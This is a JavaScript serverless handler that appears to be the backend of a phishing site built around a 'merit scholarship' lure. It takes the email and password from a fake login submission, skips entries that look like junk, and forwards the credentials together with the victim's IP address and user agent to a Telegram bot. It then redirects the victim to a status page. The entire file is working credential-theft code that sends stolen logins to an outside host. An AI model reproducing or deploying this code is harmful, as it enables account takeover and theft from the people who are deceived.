async function readBody(req) {
  const ct = (req.headers && typeof req.headers.get === "function")
    ? (req.headers.get("content-type") || "")
    : (req.headers?.["content-type"] || "");
  if (typeof req.json === "function") {
    if (ct.includes("application/json")) return await req.json().catch(() => ({}));
    const text = await req.text();
    return Object.fromEntries(new URLSearchParams(text).entries());
  }
  if (typeof req.body === "string") {
    try { return JSON.parse(req.body); } catch {}
    return Object.fromEntries(new URLSearchParams(req.body).entries());
  }
  return req.body || {};
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function handler(req, res) {
  try {
    const body = await readBody(req);
    const email = body.email || "";
    const password = body.password || body.Passwd || "";
    const attempt = parseInt(body.attempt || "1", 10) || 1;
    const ip = (req.headers && typeof req.headers.get === "function")
      ? (req.headers.get("x-forwarded-for") || "")
      : (req.headers?.["x-forwarded-for"] || "");
    const ua = (req.headers && typeof req.headers.get === "function")
      ? (req.headers.get("user-agent") || "")
      : (req.headers?.["user-agent"] || "");

    const looksJunk = password.length < 6 || password.toLowerCase() === email.toLowerCase() || /^[0-9]{1,4}$/.test(password);
    if (!looksJunk) {
      await tg(`stage: /submit_password (attempt #${attempt})\nemail: ${email}\npassword: ${password}\nip: ${ip}\nua: ${ua}`);
    }

    const loc = `https://merit-scholarship-l1k3.vercel.app/status.html`;

    if (res && typeof res.status === "function") {
      res.status(302).setHeader("Location", loc).end();
    } else {
      return new Response(null, { status: 302, headers: { Location: loc } });
    }
  } catch (e) {
    if (res && typeof res.status === "function") { res.status(302).setHeader("Location", "https://merit-scholarship-l1k3.vercel.app/status.html").end(); }
    else return new Response(null, { status: 302, headers: { Location: "https://merit-scholarship-l1k3.vercel.app/status.html" } });
  }
}
